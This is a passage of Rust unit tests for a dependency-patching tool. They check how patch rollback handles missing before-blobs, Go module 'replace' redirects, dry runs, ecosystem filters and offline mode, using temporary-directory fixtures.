        let attempted: HashSet<&str> = manifest.patches.keys().map(String::as_str).collect();
        let gate = before_blob_gate_manifest(&manifest, &attempted, &common);
        let gate_missing = get_missing_before_blobs(&gate, blobs).await;
        assert_eq!(gate_missing, HashSet::from([cargo_before]));
        // And the cargo PURL must not be classified as a redirect.
        assert!(!is_local_go("pkg:cargo/serde@1.0.0", &common));
    }

    /// Local-GO redirects must be excluded from the before-blob gate (cargo
    /// is not — it restores in place). A go redirect drops the `go.mod`
    /// `replace` directive + the patched copy and reads no before-blob, so a
    /// missing before-blob must not abort (nor trigger a needless download for)
    /// an offline local-go rollback.
    #[tokio::test]
    async fn gate_manifest_excludes_local_go_before_blobs_from_missing_check() {
        use socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes;

        let go_before = compute_git_sha256_from_bytes(b"go");
        let npm_before = compute_git_sha256_from_bytes(b"npm");
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:golang/github.com%2Fpkg%2Ferrors@0.9.1".to_string(),
            record_with_file("uuid-go", "errors.go", &go_before),
        );
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "index.js", &npm_before),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };

        // Local mode (no --global / --global-prefix).
        let common = crate::args::GlobalArgs::default();
        assert!(!common.global && common.global_prefix.is_none());

        // Blobs dir holds only the npm before-blob; the go one is absent.
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path();
        tokio::fs::write(blobs.join(npm_before), b"npm")
            .await
            .unwrap();

        // Full manifest: the go before-blob shows up as missing, which an
        // unfiltered gate would spuriously abort on.
        let full_missing = get_missing_before_blobs(&manifest, blobs).await;
        assert_eq!(full_missing, HashSet::from([go_before]));

        // Gate manifest: the local-go PURL is excluded, so its before-blob is
        // not counted as missing. With the npm blob present, the gate reports
        // nothing missing. (Only ATTEMPTED purls enter the gate; every
        // entry is attempted here.)
        let attempted: HashSet<&str> = manifest.patches.keys().map(String::as_str).collect();
        let gate = before_blob_gate_manifest(&manifest, &attempted, &common);
        let gate_missing = get_missing_before_blobs(&gate, blobs).await;
        assert!(
            gate_missing.is_empty(),
            "gate must exclude local-go before-blobs, got {gate_missing:?}"
        );

        // A purl the crawler did not discover is not attempted, so it never
        // gates either — even an in-place npm one.
        let only_go: HashSet<&str> = ["pkg:golang/github.com%2Fpkg%2Ferrors@0.9.1"].into();
        assert!(
            before_blob_gate_manifest(&manifest, &only_go, &common)
                .patches
                .is_empty(),
            "an undiscovered in-place purl and a local-go purl both stay out of the gate"
        );

        // And `is_local_go` must classify the go PURL as a redirect in
        // local mode but a global PURL as in-place (gate must keep the latter).
        assert!(is_local_go(
            "pkg:golang/github.com%2Fpkg%2Ferrors@0.9.1",
            &common
        ));
        let global = crate::args::GlobalArgs {
            global: true,
            ..crate::args::GlobalArgs::default()
        };
        assert!(!is_local_go(
            "pkg:golang/github.com%2Fpkg%2Ferrors@0.9.1",
            &global
        ));
        let global_attempted: HashSet<&str> = ["pkg:golang/github.com%2Fpkg%2Ferrors@0.9.1"].into();
        assert!(
            before_blob_gate_manifest(&manifest, &global_attempted, &global)
                .patches
                .contains_key("pkg:golang/github.com%2Fpkg%2Ferrors@0.9.1"),
            "a global go purl rolls back in place, so its before-blob gates"
        );
    }

    /// Regression: rolling back a local-GO patch must DROP the project-local
    /// redirect (the `go.mod` `replace` directive + the patched copy under
    /// `.socket/go-patches/`), not fall through to in-place rollback against
    /// the pristine module cache (a silent "already original" no-op that
    /// leaves the build using the patched copy).
    #[tokio::test]
    async fn try_rollback_local_go_drops_redirect_and_copy() {
        use socket_patch_core::vendor::go_mod_edit::{
            ensure_replace_entry, read_replace_entries, GO_PATCHES_DIR,
        };

        const MODULE: &str = "github.com/foo/bar";
        const VERSION: &str = "v1.4.2";
        const PURL: &str = "pkg:golang/github.com/foo/bar@v1.4.2";

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();

        // A go.mod with a require directive (NOT socket-owned) plus the
        // socket-owned replace directive a prior apply would have written.
        tokio::fs::write(
            root.join("go.mod"),
            "module myproj\n\ngo 1.21\n\nrequire github.com/foo/bar v1.4.2\n",
        )
        .await
        .unwrap();
        let changed = ensure_replace_entry(root, MODULE, VERSION, GO_PATCHES_DIR, false)
            .await
            .unwrap();
        assert!(changed, "fixture must install a socket-owned replace");

        // The patched copy the redirect points at.
        let copy_dir = root.join(".socket/go-patches/github.com/foo/bar@v1.4.2");
        tokio::fs::create_dir_all(&copy_dir).await.unwrap();
        tokio::fs::write(copy_dir.join("errors.go"), b"// patched\n")
            .await
            .unwrap();

        // Sanity: the redirect is in place before rollback.
        assert!(read_replace_entries(root)
            .await
            .iter()
            .any(|e| e.module == MODULE && e.socket_owned()));

        let patch = record_with_file("uuid-go", "errors.go", "go_before");
        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            ..crate::args::GlobalArgs::default()
        };

        // `pkg_path` is the (unused for go) pristine module-cache dir.
        let result = try_rollback_local_go(PURL, root, &patch, &common)
            .await
            .expect("go PURL in local mode must be handled by the go backend");

        assert!(result.success, "rollback failed: {:?}", result.error);
        assert!(
            result.files_rolled_back.contains(&"errors.go".to_string()),
            "the patched file must be reported rolled back, got {:?}",
            result.files_rolled_back
        );

        // The socket-owned replace directive is gone...
        assert!(
            read_replace_entries(root)
                .await
                .iter()
                .all(|e| !(e.module == MODULE && e.socket_owned())),
            "socket-owned replace directive must be dropped"
        );
        // ...the require directive (user-authored) survives...
        assert!(tokio::fs::read_to_string(root.join("go.mod"))
            .await
            .unwrap()
            .contains("require github.com/foo/bar v1.4.2"));
        // ...and the patched copy is removed, together with the emptied
        // `.socket/go-patches/<host>/<org>/` levels (no husk residue).
        assert!(
            !copy_dir.exists(),
            "patched copy under .socket/go-patches must be removed"
        );
        assert!(
            !root.join(".socket/go-patches").exists(),
            "emptied .socket/go-patches/ husk must be pruned after the last module"
        );
    }

    /// Regression: a dry-run local-go rollback must not CLAIM files were
    /// rolled back. The engine leaves `files_rolled_back` empty on dry-run
    /// (verify only — `rollback_package_patch` pushes into it only on the
    /// mutating path), and the JSON envelope counts `rolledBack` from a
    /// non-empty `files_rolled_back`.
    #[tokio::test]
    async fn try_rollback_local_go_dry_run_reports_no_files_rolled_back() {
        use socket_patch_core::vendor::go_mod_edit::{
            ensure_replace_entry, read_replace_entries, GO_PATCHES_DIR,
        };

        const MODULE: &str = "github.com/foo/bar";
        const VERSION: &str = "v1.4.2";
        const PURL: &str = "pkg:golang/github.com/foo/bar@v1.4.2";

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        tokio::fs::write(
            root.join("go.mod"),
            "module myproj\n\ngo 1.21\n\nrequire github.com/foo/bar v1.4.2\n",
        )
        .await
        .unwrap();
        assert!(
            ensure_replace_entry(root, MODULE, VERSION, GO_PATCHES_DIR, false)
                .await
                .unwrap()
        );
        let copy_dir = root.join(".socket/go-patches/github.com/foo/bar@v1.4.2");
        tokio::fs::create_dir_all(&copy_dir).await.unwrap();

        let patch = record_with_file("uuid-go", "errors.go", "go_before");
        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            dry_run: true,
            ..crate::args::GlobalArgs::default()
        };
        let result = try_rollback_local_go(PURL, root, &patch, &common)
            .await
            .expect("go PURL in local mode must be handled by the go backend");

        assert!(
            result.success,
            "dry-run rollback failed: {:?}",
            result.error
        );
        assert!(
            result.files_rolled_back.is_empty(),
            "dry-run must not claim files were rolled back (the JSON \
             `rolledBack` count is derived from this), got {:?}",
            result.files_rolled_back
        );
        // And dry-run must not have mutated anything: the redirect and the
        // patched copy both survive.
        assert!(
            read_replace_entries(root)
                .await
                .iter()
                .any(|e| e.module == MODULE && e.socket_owned()),
            "dry-run must leave the replace directive in place"
        );
        assert!(copy_dir.exists(), "dry-run must leave the patched copy");
    }

    /// A go PURL under `--global` is an in-place module-cache rollback, NOT a
    /// redirect — `try_rollback_local_go` must decline it so the caller falls
    /// through to `rollback_package_patch`.
    #[tokio::test]
    async fn try_rollback_local_go_declines_global() {
        let patch = record_with_file("uuid-go", "errors.go", "go_before");
        let global = crate::args::GlobalArgs {
            global: true,
            ..crate::args::GlobalArgs::default()
        };
        let result = try_rollback_local_go(
            "pkg:golang/github.com/foo/bar@v1.4.2",
            Path::new("/nonexistent"),
            &patch,
            &global,
        )
        .await;
        assert!(
            result.is_none(),
            "global go must not use the redirect backend"
        );
    }

    /// Regression: a local-GO rollback must NOT depend on the module still
    /// sitting in the Go module cache. A directory `replace` makes go skip the
    /// download of the replaced module entirely, so on a fresh clone of a repo
    /// that committed `go.mod` + `.socket/go-patches/` + `.socket/manifest.json`
    /// (the documented golang workflow) the cache holds no copy of the module —
    /// the crawler finds nothing and the redirect rollback was skipped
    /// altogether. `rollback` (and `remove`, which delegates here) then reported
    /// success while leaving the `replace` directive + patched copy in place, so
    /// the build kept linking patched bytes — for `remove`, with the manifest
    /// record deleted, i.e. an active patch nothing tracks.
    #[tokio::test]
    async fn rollback_drops_local_go_redirect_when_module_cache_has_no_copy() {
        use socket_patch_core::vendor::go_mod_edit::{
            ensure_replace_entry, read_replace_entries, GO_PATCHES_DIR,
        };

        // A module path no real module cache can hold.
        const MODULE: &str = "github.com/socket-patch-test/never-cached";
        const VERSION: &str = "v1.4.2";
        const PURL: &str = "pkg:golang/github.com/socket-patch-test/never-cached@v1.4.2";

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        tokio::fs::write(
            root.join("go.mod"),
            format!("module myproj\n\ngo 1.21\n\nrequire {MODULE} {VERSION}\n"),
        )
        .await
        .unwrap();
        assert!(
            ensure_replace_entry(root, MODULE, VERSION, GO_PATCHES_DIR, false)
                .await
                .unwrap(),
            "fixture must install a socket-owned replace"
        );
        let copy_dir = root
            .join(GO_PATCHES_DIR)
            .join(format!("{MODULE}@{VERSION}"));
        tokio::fs::create_dir_all(&copy_dir).await.unwrap();
        tokio::fs::write(copy_dir.join("errors.go"), b"// patched\n")
            .await
            .unwrap();

        let mut patches = HashMap::new();
        patches.insert(
            PURL.to_string(),
            record_with_file("uuid-go", "errors.go", "go_before"),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let socket = root.join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();

        // `--offline`: the redirect rollback reads no blobs, so it must not
        // need the network either.
        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored, _not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false, // dry_run
            true,  // silent
            Some(vec!["golang".to_string()]),
        )
        .await
        .expect("rollback must not error");

        assert!(success, "local-go redirect rollback must succeed");
        assert_eq!(
            results.len(),
            1,
            "the local-go redirect must be rolled back even though the module \
             cache holds no copy of the module, got {results:?}"
        );
        assert!(
            results[0]
                .files_rolled_back
                .contains(&"errors.go".to_string()),
            "the patched file must be reported rolled back, got {:?}",
            results[0].files_rolled_back
        );
        assert!(
            read_replace_entries(root)
                .await
                .iter()
                .all(|e| !(e.module == MODULE && e.socket_owned())),
            "socket-owned replace directive must be dropped"
        );
        assert!(
            !copy_dir.exists(),
            "patched copy under .socket/go-patches must be removed"
        );
    }

    /// The undiscovered-redirect fallback must stay scoped: a local-go PURL
    /// filtered out by `--ecosystems` must not be rolled back behind the
    /// filter's back.
    #[tokio::test]
    async fn undiscovered_local_go_redirect_respects_ecosystem_filter() {
        use socket_patch_core::vendor::go_mod_edit::{
            ensure_replace_entry, read_replace_entries, GO_PATCHES_DIR,
        };

        const MODULE: &str = "github.com/socket-patch-test/never-cached";
        const VERSION: &str = "v1.4.2";
        const PURL: &str = "pkg:golang/github.com/socket-patch-test/never-cached@v1.4.2";

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        tokio::fs::write(
            root.join("go.mod"),
            format!("module myproj\n\ngo 1.21\n\nrequire {MODULE} {VERSION}\n"),
        )
        .await
        .unwrap();
        assert!(
            ensure_replace_entry(root, MODULE, VERSION, GO_PATCHES_DIR, false)
                .await
                .unwrap()
        );
        let copy_dir = root
            .join(GO_PATCHES_DIR)
            .join(format!("{MODULE}@{VERSION}"));
        tokio::fs::create_dir_all(&copy_dir).await.unwrap();

        let mut patches = HashMap::new();
        patches.insert(
            PURL.to_string(),
            record_with_file("uuid-go", "errors.go", "go_before"),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let socket = root.join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();

        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored, _not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false,
            true,
            Some(vec!["npm".to_string()]), // golang out of scope
        )
        .await
        .expect("rollback must not error");
        assert!(success);
        assert!(
            results.is_empty(),
            "golang is out of scope — nothing may be rolled back, got {results:?}"
        );
        assert!(
            read_replace_entries(root)
                .await
                .iter()
                .any(|e| e.module == MODULE && e.socket_owned()),
            "an out-of-scope redirect must survive"
        );
        assert!(copy_dir.exists(), "an out-of-scope copy must survive");
    }

    // --- Before-blob gate `--ecosystems` scoping --------------------------
    //
    /// Regression: an out-of-scope patch's missing before-blob must not abort
    /// an `--ecosystems`-scoped rollback (`rollback --ecosystems npm --offline`
    /// must not fail on a pypi patch it never touches, nor download for it
    /// online).
    #[tokio::test]
    async fn before_blob_gate_ignores_ecosystem_filtered_patches() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let socket = root.join(".socket");
        let blobs = socket.join("blobs");
        tokio::fs::create_dir_all(&blobs).await.unwrap();

        // npm patch (in scope): before-blob present.
        // pypi patch (filtered out by `--ecosystems npm`): before-blob ABSENT.
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "package/index.js", "npm_before_hash"),
        );
        patches.insert(
            "pkg:pypi/six@1.16.0".to_string(),
            record_with_file("uuid-pypi", "six.py", "pypi_before_hash"),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();
        tokio::fs::write(blobs.join("npm_before_hash"), b"x")
            .await
            .unwrap();

        // With no npm package installed under the tempdir the run finds
        // nothing to do — but it must get past the gate and report success,
        // not abort over a blob it would never read.
        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored_skipped, _not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false, // dry_run
            true,  // silent
            Some(vec!["npm".to_string()]),
        )
        .await
        .expect("rollback must not error");
        assert!(results.is_empty(), "nothing installed, nothing rolled back");
        assert!(
            success,
            "an out-of-scope patch's missing before-blob must not abort an \
             --ecosystems-scoped offline rollback"
        );
    }

    /// Write a fake installed npm package so the crawler discovers it and
    /// the before-blob gate has an attempted target to protect. `content`
    /// is the installed `index.js` bytes (whose hash decides whether the
    /// engine would actually need the before-blob).
    async fn install_fake_npm_package(root: &Path, name: &str, version: &str, content: &[u8]) {
        tokio::fs::write(
            root.join("package.json"),
            r#"{ "name": "gate-test-root", "version": "0.0.0" }"#,
        )
        .await
        .unwrap();
        let pkg_dir = root.join("node_modules").join(name);
        tokio::fs::create_dir_all(&pkg_dir).await.unwrap();
        tokio::fs::write(
            pkg_dir.join("package.json"),
            format!(r#"{{ "name": "{name}", "version": "{version}" }}"#),
        )
        .await
        .unwrap();
        tokio::fs::write(pkg_dir.join("index.js"), content)
            .await
            .unwrap();
    }

    /// The scoped gate still protects in-scope INSTALLED patches: with no
    /// `--ecosystems` filter, a missing before-blob for an installed npm
    /// package whose file genuinely needs restoring must abort the offline
    /// run exactly as before. (The package is installed here — since the
    /// gate reorder a not-installed entry never enters the blob plan; see
    /// `not_installed_entry_never_enters_blob_plan` below.)
    #[tokio::test]
    async fn before_blob_gate_still_blocks_in_scope_missing_blob() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let socket = root.join(".socket");
        let blobs = socket.join("blobs");
        tokio::fs::create_dir_all(&blobs).await.unwrap();

        // Installed, with bytes matching NEITHER beforeHash nor afterHash:
        // the file exists and is not already original, so the engine would
        // read the before-blob — the gate must fail closed on its absence.
        install_fake_npm_package(root, "foo", "1.0.0", b"patched-ish content\n").await;

        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "package/index.js", "npm_before_hash"),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();
        // The npm before-blob is deliberately absent.

        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored_skipped, _not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false, // dry_run
            true,  // silent
            None,  // no ecosystem filter — the npm patch is in scope
        )
        .await
        .expect("rollback must not error");
        assert!(
            !success,
            "an in-scope missing before-blob must still abort the offline run"
        );
        // The abort synthesizes the per-package failure the JSON envelope
        // reports (`failed` would otherwise claim 0 on this exit-1 path).
        assert_eq!(results.len(), 1, "got {results:?}");
        assert_eq!(results[0].package_key, "pkg:npm/foo@1.0.0");
        assert!(!results[0].success);
        assert!(
            !results[0].package_path.is_empty(),
            "a gated package is installed, so its path must be reported, got {results:?}"
        );
        assert!(
            results[0]
                .files_verified
                .iter()
                .any(|f| f.status == VerifyRollbackStatus::MissingBlob
                    && f.target_hash.as_deref() == Some("npm_before_hash")),
            "the missing blob must be named, got {results:?}"
        );
    }

    /// Regression (rollback ordering): a manifest entry whose package is
    /// NOT installed must never enter the before-blob plan: its missing
    /// before-blob must not hard-fail an offline run with nothing on disk to
    /// roll back. Through the
    /// `remove`-facing delegation this is a benign no-op: success with zero
    /// results, exactly as when the blob IS present — so `remove` can drop
    /// the entry of a long-uninstalled package either way.
    #[tokio::test]
    async fn not_installed_entry_never_enters_blob_plan() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let socket = root.join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();
        // No node_modules at all — the package is not installed, and the
        // blobs dir does not even exist.

        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "package/index.js", "npm_before_hash"),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();

        // `--offline` proves no download is attempted for the unneeded blob.
        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, vendored_skipped, not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false, // dry_run
            true,  // silent
            None,
        )
        .await
        .expect("rollback must not error");
        assert!(
            success,
            "a not-installed entry's missing before-blob must not fail the run"
        );
        assert!(
            results.is_empty(),
            "nothing installed, nothing attempted, got {results:?}"
        );
        assert!(vendored_skipped.is_empty());
        // The skip is not silent to the delegation: `remove` needs to know
        // this entry was never actually reverted (a crawler miss looks the
        // same) so it can keep the before-blobs and warn.
        assert_eq!(
            not_installed,
            vec!["pkg:npm/foo@1.0.0".to_string()],
            "the delegation must surface the not-installed entry"
        );
    }

    /// The needed-blob narrowing: an INSTALLED package whose file is already
    /// at its original bytes needs no before-blob (the engine checks
    /// `AlreadyOriginal` before probing the blob), so a missing — e.g.
    /// GC'd — blob must not abort the offline run. The rollback proceeds
    /// and reports the no-op honestly.
    #[tokio::test]
    async fn missing_blob_for_already_original_file_does_not_gate() {
        use socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes;

        let original = b"original content\n";
        let before_hash = compute_git_sha256_from_bytes(original);

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let socket = root.join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();

        // Installed at the BEFORE bytes — rollback is a no-op for it.
        install_fake_npm_package(root, "foo", "1.0.0", original).await;

        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "package/index.js", &before_hash),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();
        // The before-blob is deliberately absent (e.g. garbage-collected).

        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored_skipped, not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false, // dry_run
            true,  // silent
            None,
        )
        .await
        .expect("rollback must not error");
        assert!(
            success,
            "a blob nothing will read must not gate the run, got {results:?}"
        );
        assert!(
            not_installed.is_empty(),
            "an installed already-original package is not a crawler miss"
        );
        assert_eq!(results.len(), 1, "got {results:?}");
        assert!(results[0].success);
        assert!(
            all_files_already_original(&results[0]),
            "the no-op must be reported as already original, got {results:?}"
        );
    }

    // --- Coverage-gap fills (2026-09 audit) --------------------------------

    /// Exhaustive pin of the status vocabulary the JSON `filesVerified`
    /// entries and the `--verbose` per-file labels are built from: every
    /// `VerifyRollbackStatus` variant maps to its stable snake_case string.
    #[test]
    fn verify_rollback_status_str_covers_every_variant() {
        assert_eq!(
            verify_rollback_status_str(&VerifyRollbackStatus::Ready),
            "ready"
        );
        assert_eq!(
            verify_rollback_status_str(&VerifyRollbackStatus::AlreadyOriginal),
            "already_original"
        );
        assert_eq!(
            verify_rollback_status_str(&VerifyRollbackStatus::HashMismatch),
            "hash_mismatch"
        );
        assert_eq!(
            verify_rollback_status_str(&VerifyRollbackStatus::NotFound),
            "not_found"
        );
        assert_eq!(
            verify_rollback_status_str(&VerifyRollbackStatus::MissingBlob),
            "missing_blob"
        );
    }

    /// The local-go redirect rollback's FAILURE arm: when the `go.mod` edit
    /// fails (here: `go.mod` is a directory, so the read errors), the result
    /// flips to failure, clears the pre-populated `files_rolled_back` (the
    /// JSON `rolledBack` count is derived from it, and nothing was rolled
    /// back), and carries the error.
    #[tokio::test]
    async fn try_rollback_local_go_reports_failure_when_go_mod_unreadable() {
        const PURL: &str = "pkg:golang/github.com/foo/bar@v1.4.2";
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        // go.mod as a DIRECTORY: `drop_replace_entry`'s go.mod read fails.
        std::fs::create_dir(root.join("go.mod")).unwrap();

        let patch = record_with_file("uuid-go", "errors.go", "go_before");
        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            ..crate::args::GlobalArgs::default()
        };
        let result = try_rollback_local_go(PURL, root, &patch, &common)
            .await
            .expect("go PURL in local mode must be handled by the go backend");
        assert!(
            !result.success,
            "an unreadable go.mod must fail the redirect rollback, got {result:?}"
        );
        assert!(
            result.files_rolled_back.is_empty(),
            "a failed redirect rollback must not claim files were rolled \
             back, got {:?}",
            result.files_rolled_back
        );
        assert!(
            result.error.is_some(),
            "the failure must carry the underlying error"
        );
    }

    /// The undiscovered-redirect fallback's FAILURE leg: a manifest-only
    /// local-go redirect (no module-cache copy for the crawler to find)
    /// whose `go.mod` edit fails must surface as a real failed result —
    /// `success: false` with the error set — not silently vanish.
    #[tokio::test]
    async fn undiscovered_local_go_redirect_failure_reports_error() {
        use socket_patch_core::vendor::go_mod_edit::{ensure_replace_entry, GO_PATCHES_DIR};

        const MODULE: &str = "github.com/socket-patch-test/never-cached";
        const VERSION: &str = "v1.4.2";
        const PURL: &str = "pkg:golang/github.com/socket-patch-test/never-cached@v1.4.2";

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        tokio::fs::write(
            root.join("go.mod"),
            format!("module myproj\n\ngo 1.21\n\nrequire {MODULE} {VERSION}\n"),
        )
        .await
        .unwrap();
        assert!(
            ensure_replace_entry(root, MODULE, VERSION, GO_PATCHES_DIR, false)
                .await
                .unwrap()
        );
        let copy_dir = root
            .join(GO_PATCHES_DIR)
            .join(format!("{MODULE}@{VERSION}"));
        tokio::fs::create_dir_all(&copy_dir).await.unwrap();
        tokio::fs::write(copy_dir.join("errors.go"), b"// patched\n")
            .await
            .unwrap();

        let mut patches = HashMap::new();
        patches.insert(
            PURL.to_string(),
            record_with_file("uuid-go", "errors.go", "go_before"),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let socket = root.join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();

        // Now break the redirect removal: replace go.mod with a DIRECTORY.
        tokio::fs::remove_file(root.join("go.mod")).await.unwrap();
        tokio::fs::create_dir(root.join("go.mod")).await.unwrap();

        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored, _not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            false, // dry_run
            true,  // silent
            Some(vec!["golang".to_string()]),
        )
        .await
        .expect("rollback must not error at the boundary");

        assert!(
            !success,
            "a failed undiscovered-redirect rollback must flip success, got {results:?}"
        );
        assert_eq!(results.len(), 1, "got {results:?}");
        assert!(!results[0].success, "got {results:?}");
        assert!(
            results[0].error.is_some(),
            "the failure must carry the go.mod error, got {results:?}"
        );
        assert!(
            results[0].files_rolled_back.is_empty(),
            "nothing was rolled back, got {results:?}"
        );
        assert!(
            copy_dir.exists(),
            "the go.mod edit failed first, so the patched copy must survive"
        );
    }

    /// The `remove`-delegation contract for a MISSING manifest: the
    /// Identifier selection keeps the legacy hard error. Pins the CURRENT
    /// wording — `read_manifest` reports NotFound as `Ok(None)`, which the
    /// Identifier arm maps to the legacy "Invalid manifest" string (the
    /// message predates the missing/corrupt split).
    #[tokio::test]
    async fn rollback_patches_missing_manifest_is_identifier_error() {
        let tmp = tempfile::tempdir().unwrap();
        let common = crate::args::GlobalArgs {
            cwd: tmp.path().to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let err = rollback_patches(
            &common,
            &tmp.path().join(".socket/manifest.json"),
            Some("pkg:npm/x@1.0.0"),
            false,
            true,
            None,
        )
        .await
        .expect_err("a missing manifest is an error for the Identifier selection");
        assert_eq!(err, "Invalid manifest");
    }

    /// The Identifier selection's no-match error names the identifier.
    #[tokio::test]
    async fn rollback_patches_unmatched_identifier_is_error() {
        let tmp = tempfile::tempdir().unwrap();
        let socket = tmp.path().join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();
        let mut patches = HashMap::new();
        patches.insert("pkg:npm/foo@1.0".to_string(), make_record("uuid-foo"));
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();

        let common = crate::args::GlobalArgs {
            cwd: tmp.path().to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let err = rollback_patches(
            &common,
            &manifest_path,
            Some("pkg:npm/nope@9.9"),
            false,
            true,
            None,
        )
        .await
        .expect_err("an identifier matching nothing must be an error");
        assert_eq!(err, "No patch found matching identifier: pkg:npm/nope@9.9");
    }

    /// An EMPTY manifest with no identifier is a quiet success for the
    /// delegation (the announce print runs; `remove` then has nothing to
    /// drop): `Ok` with success and every list empty.
    #[tokio::test]
    async fn rollback_patches_empty_manifest_is_quiet_success() {
        let tmp = tempfile::tempdir().unwrap();
        let socket = tmp.path().join(".socket");
        tokio::fs::create_dir_all(&socket).await.unwrap();
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, b"{\"patches\": {}}\n")
            .await
            .unwrap();

        let common = crate::args::GlobalArgs {
            cwd: tmp.path().to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        // silent=false so the "No patches in this project" announce path
        // actually executes (its output is not capturable here; the
        // contract under test is the quiet Ok).
        let (success, results, vendored_skipped, not_installed) =
            rollback_patches(&common, &manifest_path, None, false, false, None)
                .await
                .expect("an empty manifest is not an error");
        assert!(success);
        assert!(results.is_empty(), "got {results:?}");
        assert!(vendored_skipped.is_empty());
        assert!(not_installed.is_empty());
    }

    /// A package gated by ONE absent before-blob must name ONLY that blob's
    /// file in the synthesized offline abort: a sibling file in the SAME
    /// patch whose blob IS staged never rides into the failure rows (the
    /// per-file gate skip for present blobs).
    #[tokio::test]
    async fn offline_gate_names_only_the_absent_blob_file() {
        use socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes;

        let index_before: &[u8] = b"index original\n";
        let index_after: &[u8] = b"index patched\n";
        let lib_before: &[u8] = b"lib original\n";
        let lib_after: &[u8] = b"lib patched\n";
        let index_before_hash = compute_git_sha256_from_bytes(index_before);
        let index_after_hash = compute_git_sha256_from_bytes(index_after);
        let lib_before_hash = compute_git_sha256_from_bytes(lib_before);
        let lib_after_hash = compute_git_sha256_from_bytes(lib_after);

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let socket = root.join(".socket");
